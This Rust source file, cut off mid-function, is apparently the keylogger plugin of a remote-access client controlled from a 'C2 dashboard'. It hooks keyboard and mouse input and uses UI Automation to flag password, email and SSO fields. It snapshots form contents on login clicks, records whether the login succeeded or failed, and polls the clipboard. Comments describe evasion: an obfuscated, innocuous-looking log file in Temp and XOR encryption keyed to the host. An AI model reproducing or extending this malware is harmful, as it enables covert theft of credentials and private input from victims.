use crate::plugins::Plugin;
use anyhow::Result;
use async_trait::async_trait;
use shared::models::keylogger::{KeyloggerAction, KeyloggerResponse};
use shared::protocol::command::{ACTION_KEYLOGGER, PLUGIN_KEYLOGGER};
use shared::protocol::response::ClientResponse;
use std::sync::atomic::{AtomicU8, Ordering};
use tokio::sync::mpsc;
use tokio::task;

#[cfg(windows)]
use windows::Win32::{
    Foundation::{HINSTANCE, HWND, LPARAM, LRESULT, WPARAM, CloseHandle},
    System::Threading::{GetCurrentThreadId, OpenProcess, QueryFullProcessImageNameW, PROCESS_QUERY_LIMITED_INFORMATION, PROCESS_NAME_FORMAT},
    UI::{
        Input::KeyboardAndMouse::{
            GetKeyboardState, MapVirtualKeyW, MAPVK_VK_TO_VSC, ToUnicodeEx, GetKeyboardLayout, GetAsyncKeyState, GetKeyState
        },
        WindowsAndMessaging::{
            CallNextHookEx, DispatchMessageW, GetMessageW, SetWindowsHookExW,
            UnhookWindowsHookEx, HHOOK, MSG, WM_KEYDOWN, WM_SYSKEYDOWN,
            WH_KEYBOARD_LL, KBDLLHOOKSTRUCT, GetForegroundWindow, GetWindowThreadProcessId, PostThreadMessageW, WM_QUIT
        },
    },
};

use std::sync::{Mutex, LazyLock};

// Bit 0 = Live Logging (1), Bit 1 = Offline Logging (2)
static LOGGING_STATE: AtomicU8 = AtomicU8::new(0); // 0 = off, 1 = live only, 2 = offline only, 3 = both
#[cfg(windows)]
static HOOK_THREAD_ID: std::sync::atomic::AtomicU32 = std::sync::atomic::AtomicU32::new(0);
#[cfg(windows)]
static CAPS_LOCK_TOGGLED: std::sync::atomic::AtomicU8 = std::sync::atomic::AtomicU8::new(0);
#[cfg(windows)]
static LAST_FOCUSED_FIELD: LazyLock<Mutex<String>> = LazyLock::new(|| Mutex::new(String::new()));
#[cfg(windows)]
static LAST_CLIPBOARD_HASH: std::sync::atomic::AtomicU64 = std::sync::atomic::AtomicU64::new(0);
#[cfg(windows)]
static AUTOFILL_CACHE: LazyLock<Mutex<std::collections::HashMap<String, String>>> = LazyLock::new(|| Mutex::new(std::collections::HashMap::new()));
#[cfg(windows)]
#[allow(dead_code)]
static AUTOFILL_POLL_TIME: LazyLock<Mutex<std::time::Instant>> = LazyLock::new(|| Mutex::new(std::time::Instant::now()));

#[cfg(windows)]
fn is_any_logging_active() -> bool {
    LOGGING_STATE.load(Ordering::SeqCst) > 0
}



#[cfg(windows)]
static KEY_CHANNEL: LazyLock<(std::sync::mpsc::Sender<String>, Mutex<std::sync::mpsc::Receiver<String>>)> = LazyLock::new(|| {
    let (s, r) = std::sync::mpsc::channel();
    (s, Mutex::new(r))
});

#[cfg(windows)]
#[allow(dead_code)]
struct WindowCache {
    hwnd: isize,
    title: String,
    last_update: std::time::Instant,
}

#[cfg(windows)]
static WINDOW_CACHE: LazyLock<Mutex<WindowCache>> = LazyLock::new(|| Mutex::new(WindowCache {
    hwnd: 0,
    title: String::new(),
    last_update: std::time::Instant::now(),
}));



#[cfg(windows)]
static MOUSE_CHANNEL: LazyLock<(std::sync::mpsc::Sender<(i32, i32, isize)>, Mutex<std::sync::mpsc::Receiver<(i32, i32, isize)>>)> = LazyLock::new(|| {
    let (s, r) = std::sync::mpsc::channel();
    (s, Mutex::new(r))
});

#[cfg(windows)]
static HOOK_MOUSE_ID: std::sync::atomic::AtomicUsize = std::sync::atomic::AtomicUsize::new(0);


#[cfg(windows)]
fn get_clipboard_text_win32() -> Option<String> {
    crate::sys::clipboard::get_clipboard_text_win32().ok()
}

#[cfg(windows)]
fn get_window_process_name(hwnd: HWND) -> String {
    unsafe {
        let mut process_id = 0;
        windows::Win32::UI::WindowsAndMessaging::GetWindowThreadProcessId(hwnd, Some(&mut process_id));
        if process_id == 0 {
            return String::new();
        }

        let mut process_name = String::new();
        if let Ok(handle) = OpenProcess(
            PROCESS_QUERY_LIMITED_INFORMATION,
            false,
            process_id,
        ) {
            let mut exe_path: [u16; 512] = [0; 512];
            let mut path_len = exe_path.len() as u32;
            if QueryFullProcessImageNameW(
                handle,
                PROCESS_NAME_FORMAT(0),
                windows::core::PWSTR(exe_path.as_mut_ptr()),
                &mut path_len,
            ).is_ok() {
                let full_path = String::from_utf16_lossy(&exe_path[..path_len as usize]);
                if let Some(pos) = full_path.rfind('\\') {
                    process_name = full_path[pos + 1..].to_string();
                } else {
                    process_name = full_path;
                }
            }
            let _ = CloseHandle(handle);
        }
        process_name
    }
}

#[cfg(windows)]
fn get_active_window_info() -> Option<String> {
    unsafe {
        let hwnd = windows::Win32::UI::WindowsAndMessaging::GetForegroundWindow();
        if hwnd.0 == 0 {
            return None;
        }

        let mut title: [u16; 512] = [0; 512];
        let mut result = 0usize;

        let success = windows::Win32::UI::WindowsAndMessaging::SendMessageTimeoutW(
            hwnd,
            windows::Win32::UI::WindowsAndMessaging::WM_GETTEXT,
            windows::Win32::Foundation::WPARAM(title.len()),
            windows::Win32::Foundation::LPARAM(title.as_mut_ptr() as isize),
            windows::Win32::UI::WindowsAndMessaging::SMTO_ABORTIFHUNG,
            50,
            Some(&mut result),
        );

        let mut title_str = String::new();
        if success.0 != 0 && result > 0 {
            let len = result.min(title.len() - 1);
            let raw_title = String::from_utf16_lossy(&title[..len]);
            // Strip leading asterisk and spaces to avoid new sections when a document is marked as modified
            title_str = raw_title.trim_start_matches(|c| c == '*' || c == ' ').to_string();
        }

        let process_name = get_window_process_name(hwnd);

        if title_str.is_empty() && process_name.is_empty() {
            return None;
        }

        // We fetch the field info from the background thread's cache to avoid blocking the hook thread
        let sensitive_type = LAST_FOCUSED_FIELD.lock().unwrap().clone();
        let mut is_sensitive = !sensitive_type.is_empty();

        // Extremely smart fallback using window title context if UIAutomation hasn't found anything
        let mut fallback_type = String::new();
        if !is_sensitive && !title_str.is_empty() {
            let title_lower = title_str.to_lowercase();
            let is_mail = title_lower.contains("gmail") || title_lower.contains("proton") || title_lower.contains("outlook") || title_lower.contains("mail");
            let is_auth = title_lower.contains("login") || title_lower.contains("logga in") || title_lower.contains("sign in") || title_lower.contains("inloggning") || title_lower.contains("välkommen") || title_lower.contains("account") || title_lower.contains("konto") || title_lower.contains("oauth") || title_lower.contains("authorize");
            
            // Catch Google Sign-in / SSO specifically
            let is_sso = title_lower.contains("logga in med google") 
                || title_lower.contains("sign in with google") 
                || title_lower.contains("github - authorize") 
                || title_lower.contains("microsoft - log in") 
                || title_lower.contains("single sign-on")
                || title_lower.split_whitespace().any(|word| word == "sso" || word.starts_with("sso-") || word.ends_with("-sso"))
                || title_lower.contains("(sso)")
                || title_lower.contains("[sso]");
            
            if is_auth || is_sso {
                is_sensitive = true;
                if is_mail {
                    fallback_type = "EMAIL".to_string();
                } else if is_sso {
                    fallback_type = "SSO / OAUTH".to_string();
                } else {
                    fallback_type = "USERNAME".to_string();
                }
            }
        }
        
        let mut window_desc = format!("{} ({})", if title_str.is_empty() { "Unknown Window" } else { &title_str }, process_name);
        if is_sensitive {
            let field_type = if !sensitive_type.is_empty() { sensitive_type } else { fallback_type };
            window_desc.push_str(&format!(" [{} FIELD]", field_type));
        }
        
        Some(window_desc)
    }
}

pub struct KeyloggerPlugin {
    response_sender: mpsc::Sender<ClientResponse>,
    streaming_state: std::sync::Arc<crate::plugins::StreamingState>,
}

#[cfg(windows)]
fn get_offline_log_path() -> std::path::PathBuf {
    let mut path = std::env::temp_dir();
    // Evasion: save to Temp with an innocuous name, dynamically decrypted at runtime
    path.push(obf_macro::obf!("win32_font_cache_sys.dat"));
    path
}

#[cfg(windows)]
static DERIVED_KEY: std::sync::LazyLock<[u8; 8]> = std::sync::LazyLock::new(|| {
    use std::hash::{Hash, Hasher};
    let mut hasher = std::collections::hash_map::DefaultHasher::new();
    sysinfo::System::host_name().unwrap_or_default().hash(&mut hasher);
    hasher.finish().to_le_bytes()
});

#[cfg(windows)]
fn xor_encrypt_decrypt(data: &[u8], offset: usize) -> Vec<u8> {
    data.iter()
        .enumerate()
        .map(|(i, b)| b ^ DERIVED_KEY[(i + offset) % DERIVED_KEY.len()])
        .collect()
}

impl KeyloggerPlugin {
    #[must_use]
    pub fn new(
        response_sender: mpsc::Sender<ClientResponse>,
        streaming_state: std::sync::Arc<crate::plugins::StreamingState>,
    ) -> Self {
        Self {
            response_sender,
            streaming_state,
        }
    }

    #[cfg(windows)]
    fn start(&self) -> Result<KeyloggerResponse> {
        let old_state = LOGGING_STATE.fetch_or(1, Ordering::SeqCst);
        if (old_state & 1) != 0 {
            return Ok(KeyloggerResponse::Error(obf_macro::obf!("Keylogger is already running").to_string()));
        }

        self.streaming_state.keylogger.store(true, Ordering::SeqCst);
        let sender_clone = self.response_sender.clone();
        let streaming_state_clone = self.streaming_state.clone();

        if old_state == 0 {
            task::spawn_blocking(move || {
                Self::hook_loop(sender_clone, streaming_state_clone);
            });
        }

        Ok(KeyloggerResponse::Started)
    }

    #[cfg(windows)]
    fn stop(&self) -> Result<KeyloggerResponse> {
        let old_state = LOGGING_STATE.fetch_and(!1, Ordering::SeqCst);
        if (old_state & 1) == 0 {
            return Ok(KeyloggerResponse::Error(obf_macro::obf!("Keylogger is not running").to_string()));
        }

        self.streaming_state.keylogger.store(false, Ordering::SeqCst);

        if !is_any_logging_active() {
            let tid = HOOK_THREAD_ID.swap(0, Ordering::SeqCst);
            if tid != 0 {
                unsafe { PostThreadMessageW(tid, WM_QUIT, WPARAM(0), LPARAM(0)).ok(); }
            }
        }

        Ok(KeyloggerResponse::Stopped)
    }

    #[cfg(windows)]
    fn start_offline(&self) -> Result<KeyloggerResponse> {
        let old_state = LOGGING_STATE.fetch_or(2, Ordering::SeqCst);
        if (old_state & 2) != 0 {
            return Ok(KeyloggerResponse::Error(obf_macro::obf!("Offline Keylogger is already running").to_string()));
        }

        let sender_clone = self.response_sender.clone();
        let streaming_state_clone = self.streaming_state.clone();
        
        if old_state == 0 {
            task::spawn_blocking(move || {
                Self::hook_loop(sender_clone, streaming_state_clone);
            });
        }

        Ok(KeyloggerResponse::OfflineStarted)
    }

    #[cfg(windows)]
    fn stop_offline(&self) -> Result<KeyloggerResponse> {
        let old_state = LOGGING_STATE.fetch_and(!2, Ordering::SeqCst);
        if (old_state & 2) == 0 {
            return Ok(KeyloggerResponse::Error(obf_macro::obf!("Offline Keylogger is not running").to_string()));
        }

        if !is_any_logging_active() {
            let tid = HOOK_THREAD_ID.swap(0, Ordering::SeqCst);
            if tid != 0 {
                unsafe { PostThreadMessageW(tid, WM_QUIT, WPARAM(0), LPARAM(0)).ok(); }
            }
        }

        Ok(KeyloggerResponse::OfflineStopped)
    }

    #[cfg(windows)]
    fn hook_loop(sender: mpsc::Sender<ClientResponse>, streaming_state: std::sync::Arc<crate::plugins::StreamingState>) {
        unsafe {
            HOOK_THREAD_ID.store(GetCurrentThreadId(), Ordering::SeqCst);
            
            // Sync initial Caps Lock state from OS
            let initial_caps = (GetKeyState(0x14) & 1) as u8;
            CAPS_LOCK_TOGGLED.store(initial_caps, Ordering::SeqCst);

            let hook = SetWindowsHookExW(
                WH_KEYBOARD_LL,
                Some(Self::hook_callback),
                HINSTANCE(0),
                0,
            );

            let mouse_hook = SetWindowsHookExW(
                windows::Win32::UI::WindowsAndMessaging::WH_MOUSE_LL,
                Some(Self::mouse_hook_callback),
                HINSTANCE(0),
                0,
            );

            let hhook = match hook {
                Ok(h) => h,
                Err(_) => {
                    HOOK_THREAD_ID.store(0, Ordering::SeqCst);
                    return;
                }
            };
            
            if let Ok(mh) = mouse_hook {
                HOOK_MOUSE_ID.store(mh.0 as usize, Ordering::SeqCst);
            }
            
            // Spawn background thread to periodically flush buffer and handle heavy IO/Crypto operations
            let sender_clone = sender.clone();
            std::thread::spawn(move || {
                 let mut last_clipboard_poll = std::time::Instant::now();
                 let mut last_uia_poll = std::time::Instant::now();
                 let mut last_click_info: Option<(std::time::Instant, String, isize)> = None;
                
                let uiautomation = uiautomation::UIAutomation::new().ok();
                
                loop {
                    std::thread::sleep(std::time::Duration::from_millis(10)); // 10ms for ultra responsiveness live streaming
                    if !is_any_logging_active() {
                        break;
                    }
                    
                    let mut raw_events = Vec::new();
                    if let Ok(rx) = KEY_CHANNEL.1.try_lock() {
                        while let Ok(msg) = rx.try_recv() {
                            raw_events.push(msg);
                        }
                    }
                    
                    let has_input = !raw_events.is_empty();
                                        // Poll focused element in background
                    if let Some(automation) = &uiautomation {
                        let elapsed = last_uia_poll.elapsed();
                        // Poll periodically (every 500ms) or immediately if we have input and haven't polled in 100ms
                        if elapsed >= std::time::Duration::from_millis(500) || (has_input && elapsed >= std::time::Duration::from_millis(100)) {
                            last_uia_poll = std::time::Instant::now();
                            let mut new_sensitive_type = String::new();
                            if let Ok(focused) = automation.get_focused_element() {
                                if let Ok(true) = focused.is_password() {
                                    new_sensitive_type = "PASSWORD".to_string();
                                } else {
                                    if let Ok(name) = focused.get_name() {
                                        let name_lower = name.to_lowercase();
                                        if name_lower.contains("email") || name_lower.contains("e-mail") || name_lower.contains("e-post") || name_lower.contains("epost") || name_lower.contains("identifier") {
                                            new_sensitive_type = "EMAIL".to_string();
                                        } else if name_lower.contains("user") || name_lower.contains("användar") || name_lower.contains("login") || name_lower.contains("konto") || name_lower.contains("account") {
                                            new_sensitive_type = "USERNAME".to_string();
                                        }
                                    }
                                    if new_sensitive_type.is_empty() {
                                        if let Ok(id) = focused.get_automation_id() {
                                            let id_lower = id.to_lowercase();
                                            if id_lower.contains("email") || id_lower.contains("e-post") || id_lower.contains("identifier") {
                                                new_sensitive_type = "EMAIL".to_string();
                                            } else if id_lower.contains("user") || id_lower.contains("login") {
                                                new_sensitive_type = "USERNAME".to_string();
                                            }
                                        }
                                    }
                                }
                                
                                // Walk up to the top-level form/window root and recursively collect all Edit controls
                                if let Ok(walker) = automation.get_control_view_walker() {
                                    let mut form_root = focused.clone();
                                    for _ in 0..10 {
                                        if let Ok(parent) = walker.get_parent(&form_root) {
                                            form_root = parent;
                                        } else {
                                            break;
                                        }
                                    }
                                    
                                    let mut edit_elements = Vec::new();
                                    fn collect_edits(walker: &uiautomation::UITreeWalker, element: &uiautomation::UIElement, edits: &mut Vec<uiautomation::UIElement>, depth: i32) {
                                        if depth > 40 { return; }
                                        if let Ok(ctype) = element.get_control_type() {
                                            if ctype as i32 == 50004 { // Edit control
                                                edits.push(element.clone());
                                            }
                                        }
                                        if let Ok(child) = walker.get_first_child(element) {
                                            collect_edits(walker, &child, edits, depth + 1);
                                            let mut next = child;
                                            while let Ok(sibling) = walker.get_next_sibling(&next) {
                                                collect_edits(walker, &sibling, edits, depth + 1);
                                                next = sibling;
                                            }
                                        }
                                    }
                                    collect_edits(&walker, &form_root, &mut edit_elements, 0);
                                    
                                    // Process all collected Edit controls
                                    for (idx, el) in edit_elements.iter().enumerate() {
                                        // Ignore Explorer fields to avoid spamming folder item list attributes
                                        if let Ok(class) = el.get_classname() {
                                             let class_lower = class.to_lowercase();
                                             // Ignore browser address bars / omnibox inputs
                                             if class_lower.contains("omnibox") || class_lower.contains("addressband") || class_lower == "uiproperty" {
                                                 continue;
                                             }
                                        }

                                        if let Ok(pattern) = el.get_pattern::<uiautomation::patterns::UIValuePattern>() {
                                            if let Ok(val) = pattern.get_value() {
                                                if !val.is_empty() {
                                                    let name = el.get_name().unwrap_or_default();
                                                    let id = el.get_automation_id().unwrap_or_default();
                                                    // Stable and collision-free cache key:
                                                    let key = format!("idx_{}:{}:{}", idx, id, name);
                                                    
                                                    let is_pwd = el.is_password().unwrap_or(false);
                                                    
                                                    // Check if focused
                                                    let is_focused = if let Ok(focused_id) = focused.get_runtime_id() {
                                                        if let Ok(el_id) = el.get_runtime_id() {
                                                            focused_id == el_id
                                                        } else {
                                                            false
                                                        }
                                                    } else {
                                                        false
                                                    };
                                                    
                                                    let mut cache = AUTOFILL_CACHE.lock().unwrap();
                                                    let entry = cache.entry(key.clone()).or_insert_with(String::new);
                                                    
                                                    if *entry != val {
                                                        let mut should_log = false;
                                                        if !is_focused {
                                                            // For non-focused elements, any non-empty value change is programmatic/autofill
                                                            should_log = true;
                                                        } else {
                                                            // For the focused element, distinguish manual typing from programmatic input:
                                                            // - Jump of > 2 characters
                                                            // - OR empty value becomes >= 3 characters
                                                            let diff = (val.chars().count() as isize - entry.chars().count() as isize).abs();
                                                            if diff > 2 || (entry.is_empty() && val.chars().count() >= 3) {
                                                                should_log = true;
                                                            }
                                                        }
                                                        
                                                        if should_log {
                                                            let display_old = if is_pwd { format!("[PASSWORD (len={})]", entry.chars().count()) } else { entry.clone() };
                                                            let display_new = if is_pwd { format!("[PASSWORD (len={})]", val.chars().count()) } else { val.clone() };
                                                            raw_events.push(format!("\n\n[AUTOFILL / VALUE CHANGED ({}): '{}' -> '{}']\n", if name.is_empty() { format!("Field#{}", idx) } else { name.clone() }, display_old, display_new));
                                                        }
                                                        *entry = val.clone();
                                                    }
                                                }
                                            }
                                        }
                                    }
                                }
                            }
                            
                            let mut force_banner = false;
                            {
                                let mut cache = LAST_FOCUSED_FIELD.lock().unwrap();
                                if *cache != new_sensitive_type {
                                    *cache = new_sensitive_type;
                                    force_banner = true;
                                }
                            }
                            
                            if force_banner {
                                if let Ok(mut cache) = WINDOW_CACHE.try_lock() {
                                    cache.title.clear();
                                    cache.hwnd = 0;
                                }
                            }
                        }
                    }
                    
                    // Process mouse clicks
                    if let Some(automation) = &uiautomation {
                        if let Ok(rx) = MOUSE_CHANNEL.1.try_lock() {
                            let find_clickable_ancestor = |automation: &uiautomation::UIAutomation, element: &uiautomation::UIElement| -> Option<(i32, String)> {
                                let walker = automation.get_control_view_walker().ok()?;
                                let mut current = element.clone();
                                let mut best_name = String::new();

                                for _ in 0..10 {
                                    // Check if we hit any system / taskbar / desktop class
                                    if let Ok(class_name) = current.get_classname() {
                                        let class_lower = class_name.to_lowercase();
                                        if class_lower == "shell_traywnd" 
                                            || class_lower == "shell_secondarytraywnd" 
                                            || class_lower == "workerw" 
                                            || class_lower == "progman" 
                                            || class_lower == "mstasklistwclass" 
                                        {
                                            return None; // Ignore taskbar and desktop clicks entirely
                                        }
                                    }

                                    if best_name.is_empty() {
                                        if let Ok(name) = current.get_name() {
                                            let name = name.trim().to_string();
                                            if !name.is_empty() && name.len() <= 50 {
                                                best_name = name;
                                            }
                                        }
                                    }

                                    if !best_name.is_empty() {
                                        let name_lower = best_name.to_lowercase();
                                        let is_high_interest = name_lower == "nästa" 
                                            || name_lower == "next" 
                                            || name_lower == "logga in" 
                                            || name_lower == "log in" 
                                            || name_lower == "sign in" 
                                            || name_lower == "submit" 
                                            || name_lower == "fortsätt" 
                                            || name_lower == "continue";
                                            
                                        if is_high_interest {
                                            return Some((50000, best_name)); // Always return high interest button clicks immediately
                                        }
                                    }

                                    if let Ok(control_type) = current.get_control_type() {
                                        let control_type_id = control_type as i32;
                                        if control_type_id == 50000 || control_type_id == 50005 || control_type_id == 50011 { // Button, Hyperlink, MenuItem
                                            let final_name = if !best_name.is_empty() {
                                                best_name.clone()
                                            } else if let Ok(name) = current.get_name() {
                                                name.trim().to_string()
                                            } else {
                                                String::new()
                                            };

                                            let name_lower = final_name.to_lowercase();
                                            
                                            // Ignore window titlebar controls
                                            if name_lower == "minimera" || name_lower == "minimize"
                                                || name_lower == "maximera" || name_lower == "maximize"
                                                || name_lower == "stäng" || name_lower == "close"
                                                || name_lower == "återställ" || name_lower == "restore"
                                            {
                                                return None;
                                            }

                                            // Ignore taskbar buttons/tooltips leak
                                            if name_lower.contains("running window") || name_lower.contains("running windows") {
                                                return None;
                                            }

                                            if !final_name.is_empty() && final_name.len() <= 50 {
                                                return Some((control_type_id, final_name));
                                            }
                                        }
                                    }
                                    if let Ok(parent) = walker.get_parent(&current) {
                                        current = parent;
                                    } else {
                                        break;
                                    }
                                }
                                None
                            };

                            while let Ok((x, y, click_hwnd_val)) = rx.try_recv() {
                                let point = uiautomation::types::Point::new(x, y);
                                if let Ok(element) = automation.element_from_point(point) {
                                    if let Some((control_type, name)) = find_clickable_ancestor(automation, &element) {
                                        let type_str = match control_type {
                                            50000 => "BUTTON",
                                            50005 => "LINK",
                                            _ => "MENU",
                                        };
                                        raw_events.push(format!("\n[CLICKED {}: {}]\n", type_str, name));
                                        
                                        // Take a complete snapshot of all non-empty fields in the form/window on button click
                                        if type_str == "BUTTON" {
                                            if let Ok(focused) = automation.get_focused_element() {
                                                if let Ok(walker) = automation.get_control_view_walker() {
                                                    let mut form_root = focused.clone();
                                                    for _ in 0..10 {
                                                        if let Ok(parent) = walker.get_parent(&form_root) {
                                                            form_root = parent;
                                                        } else {
                                                            break;
                                                        }
                                                    }
                                                    
                                                    let mut edit_elements = Vec::new();
                                                    fn collect_edits(walker: &uiautomation::UITreeWalker, element: &uiautomation::UIElement, edits: &mut Vec<uiautomation::UIElement>, depth: i32) {
                                                        if depth > 40 { return; }
                                                        if let Ok(ctype) = element.get_control_type() {
                                                            if ctype as i32 == 50004 { // Edit control
                                                                edits.push(element.clone());
                                                            }
                                                        }
                                                        if let Ok(child) = walker.get_first_child(element) {
                                                            collect_edits(walker, &child, edits, depth + 1);
                                                            let mut next = child;
                                                            while let Ok(sibling) = walker.get_next_sibling(&next) {
                                                                collect_edits(walker, &sibling, edits, depth + 1);
                                                                next = sibling;
                                                            }
                                                        }
                                                    }
                                                    collect_edits(&walker, &form_root, &mut edit_elements, 0);
                                                    
                                                    let mut form_fields = Vec::new();
                                                    for (idx, el) in edit_elements.iter().enumerate() {
                                                        if let Ok(class) = el.get_classname() {
                                                             let class_lower = class.to_lowercase();
                                                             if class_lower.contains("omnibox") || class_lower.contains("addressband") || class_lower == "uiproperty" {
                                                                 continue;
                                                             }
                                                        }

                                                        if let Ok(pattern) = el.get_pattern::<uiautomation::patterns::UIValuePattern>() {
                                                            if let Ok(val) = pattern.get_value() {
                                                                if !val.is_empty() {
                                                                    let f_name = el.get_name().unwrap_or_default();
                                                                    let is_pwd = el.is_password().unwrap_or(false);
                                                                    let display_val = if is_pwd { format!("[PASSWORD (len={})]", val.len()) } else { val };
                                                                    form_fields.push(format!("{}: '{}'", if f_name.is_empty() { format!("Field#{}", idx) } else { f_name }, display_val));
                                                                }
                                                            }
                                                        }
                                                    }
                                                    if !form_fields.is_empty() {
                                                        raw_events.push(format!("[FORM SNAPSHOT: {}]\n", form_fields.join(", ")));
                                                    }
                                                }
                                            }
                                        }
                                        
                                        last_click_info = Some((std::time::Instant::now(), name, click_hwnd_val));
                                    }
                                }
                            }
                        }
                    }
                    
                    // Intelligent Error / Feedback Tracking after clicks
                    if let Some((click_time, click_name, click_hwnd)) = last_click_info.clone() {
                        let current_hwnd = GetForegroundWindow();
                            let current_hwnd_val = current_hwnd.0 as isize;
                            if current_hwnd_val == click_hwnd && click_time.elapsed() < std::time::Duration::from_millis(3000) { // Check for errors/success for 3 seconds in the SAME window
                                // Exclude C2 dashboard/client processes from scanning to prevent infinite feedback loops
                                let proc_name = get_window_process_name(current_hwnd).to_lowercase();
                                if !proc_name.contains("cumster") && !proc_name.contains("desktop") && !proc_name.contains("server") && !proc_name.contains("tauri") && !proc_name.contains("antigravity") {
                                    if let Some(automation) = &uiautomation {
                                        if let Ok(walker) = automation.get_control_view_walker() {
                                            if let Ok(focused) = automation.get_focused_element() {
                                                let mut start_node = focused;
                                                for _ in 0..4 { // Walk up a bit to get a broader view of the form
                                                    if let Ok(parent) = walker.get_parent(&start_node) {
                                                        start_node = parent;
                                                    } else {
                                                        break;
                                                    }
                                                }
                                                
                                                fn has_password_field(walker: &uiautomation::UITreeWalker, element: &uiautomation::UIElement, depth: i32) -> bool {
                                                    if depth > 50 { return false; }
                                                    if let Ok(true) = element.is_password() {
                                                        return true;
                                                    }
                                                    if let Ok(child) = walker.get_first_child(element) {
                                                        if has_password_field(walker, &child, depth + 1) {
                                                            return true;
                                                        }
                                                        let mut next = child;
                                                        while let Ok(sibling) = walker.get_next_sibling(&next) {
                                                            if has_password_field(walker, &sibling, depth + 1) {
                                                                return true;
                                                            }
                                                            next = sibling;
                                                        }
                                                    }
                                                    false
                                                }

                                                fn find_error_text(walker: &uiautomation::UITreeWalker, element: &uiautomation::UIElement, depth: i32) -> Option<String> {
                                                    if depth > 50 { return None; }
                                                    if let Ok(control_type) = element.get_control_type() {
                                                        if control_type as i32 == 50020 { // Text
                                                            if let Ok(name) = element.get_name() {
                                                                let name = name.trim();
                                                                let lower = name.to_lowercase();
                                                                if name.len() > 3 && name.len() < 150 {
                                                                    // Avoid catching long general system messages or greeting texts that are not actual errors
                                                                    let is_error = (lower.contains("error") || lower.contains("fel") || lower.contains("incorrect") 
                                                                        || lower.contains("invalid") || lower.contains("ogiltig") || lower.contains("wrong") 
                                                                        || lower.contains("misslyckades") || lower.contains("failed") || lower.contains("doesn't match") 
                                                                        || lower.contains("stämmer inte") || lower.contains("hittades inte") || lower.contains("not found")
                                                                        || lower.contains("inte rätt") || lower.contains("försök igen") || lower.contains("try again")
                                                                        // German
                                                                        || lower.contains("fehler") || lower.contains("ungültig") || lower.contains("falsch") 
                                                                        || lower.contains("fehlgeschlagen") || lower.contains("nicht gefunden") || lower.contains("erneut versuchen")
                                                                        // Spanish
                                                                        || lower.contains("incorrecto") || lower.contains("inválido") || lower.contains("falló") 
                                                                        || lower.contains("no coincide") || lower.contains("no encontrado") || lower.contains("intente de nuevo")
                                                                        // French
                                                                        || lower.contains("erreur") || lower.contains("invalide") || lower.contains("échoué") 
                                                                        || lower.contains("ne correspond pas") || lower.contains("non trouvé") || lower.contains("réessayez")
                                                                        // Portuguese
                                                                        || lower.contains("erro") || lower.contains("falhou") || lower.contains("não corresponde") 
                                                                        || lower.contains("não encontrado") || lower.contains("tente novamente")
                                                                        // Italian
                                                                        || lower.contains("errore") || lower.contains("errato") || lower.contains("non valido") 
                                                                        || lower.contains("fallito") || lower.contains("non corrisponde") || lower.contains("riprova")
                                                                        // Polish
                                                                        || lower.contains("błąd") || lower.contains("niepoprawne") || lower.contains("nieprawidłowe") 
                                                                        || lower.contains("nieudane") || lower.contains("nie znaleziono") || lower.contains("spróbuj ponownie")
                                                                        // Russian
                                                                        || lower.contains("ошибка") || lower.contains("неverný") || lower.contains("недействительный") 
                                                                        || lower.contains("сбой") || lower.contains("не найдено") || lower.contains("попробуйте"))
                                                                        // Exclude positive patterns / system feedback (like agent messages, greetings, updates)
                                                                        && !lower.contains("implementerat") && !lower.contains("välkommen") && !lower.contains("welcome")
                                                                        && !lower.contains("success") && !lower.contains("klar") && !lower.contains("lyckades")
                                                                        && !lower.contains("gratulerar") && !lower.contains("antigravity");
                                                                    if is_error {
                                                                        return Some(name.to_string());
                                                                    }
                                                                }
                                                            }
                                                        }
                                                    }
                                                    
                                                    if let Ok(child) = walker.get_first_child(element) {
                                                        if let Some(err) = find_error_text(walker, &child, depth + 1) {
                                                            return Some(err);
                                                        }
                                                        let mut next = child;
                                                        while let Ok(sibling) = walker.get_next_sibling(&next) {
                                                            if let Some(err) = find_error_text(walker, &sibling, depth + 1) {
                                                                return Some(err);
                                                            }
                                                            next = sibling;
                                                        }
                                                    }
                                                    None
                                                }

                                                fn find_success_text(walker: &uiautomation::UITreeWalker, element: &uiautomation::UIElement, depth: i32) -> Option<String> {
                                                    if depth > 50 { return None; }
                                                    if let Ok(control_type) = element.get_control_type() {
                                                        if control_type as i32 == 50020 { // Text
                                                            if let Ok(name) = element.get_name() {
                                                                let name = name.trim();
                                                                let lower = name.to_lowercase();
                                                                if name.len() > 3 && name.len() < 150 {
                                                                    let is_success = lower.contains("success") 
                                                                        || lower.contains("lyckades") 
                                                                        || lower.contains("välkommen") 
                                                                        || lower.contains("welcome")
                                                                        || lower.contains("inloggad") 
                                                                        || lower.contains("logged in")
                                                                        || lower.contains("verifierad") 
                                                                        || lower.contains("verified")
                                                                        || lower.contains("correct") 
                                                                        || lower.contains("rätt")
                                                                        || lower.contains("godkänd")
                                                                        || lower.contains("authorized")
                                                                        || lower.contains("completed")
                                                                        || lower.contains("done")
                                                                        || lower.contains("erfolgreich")
                                                                        || lower.contains("bienvenido")
                                                                        || lower.contains("bienvenue");
                                                                    if is_success {
                                                                        return Some(name.to_string());
                                                                    }
                                                                }
                                                            }
                                                        }
                                                    }
                                                    
                                                    if let Ok(child) = walker.get_first_child(element) {
                                                        if let Some(succ) = find_success_text(walker, &child, depth + 1) {
                                                            return Some(succ);
                                                        }
                                                        let mut next = child;
                                                        while let Ok(sibling) = walker.get_next_sibling(&next) {
                                                            if let Some(succ) = find_success_text(walker, &sibling, depth + 1) {
                                                                return Some(succ);
                                                            }
                                                            next = sibling;
                                                        }
                                                    }
                                                    None
                                                }
                                                
                                                if let Some(err_msg) = find_error_text(&walker, &start_node, 0) {
                                                    raw_events.push(format!("\n[UI ERROR DETECTED (After clicking '{}'): {}]\n", click_name, err_msg));
                                                    last_click_info = None; // Reset to avoid spamming the same error
                                                } else if !has_password_field(&walker, &start_node, 0) {
                                                    if let Some(succ_msg) = find_success_text(&walker, &start_node, 0) {
                                                        raw_events.push(format!("\n[UI SUCCESS DETECTED (After clicking '{}'): {}]\n", click_name, succ_msg));
                                                        last_click_info = None; // Reset to avoid spamming the same success message
                                                    }
                                                }
                                            }
                                        }
                                    }
                                }
                            } else if click_time.elapsed() >= std::time::Duration::from_millis(3000) {
                                last_click_info = None; // Expired
                            }
                    }

                    if last_clipboard_poll.elapsed() >= std::time::Duration::from_millis(1000) {
                        last_clipboard_poll = std::time::Instant::now();
                        if let Some(clip_text) = get_clipboard_text_win32() {
                            use std::hash::{Hash, Hasher};
                            let mut hasher = std::collections::hash_map::DefaultHasher::new();
                            clip_text.hash(&mut hasher);
                            let current_hash = hasher.finish();
                            let old_hash = LAST_CLIPBOARD_HASH.swap(current_hash, Ordering::Relaxed);
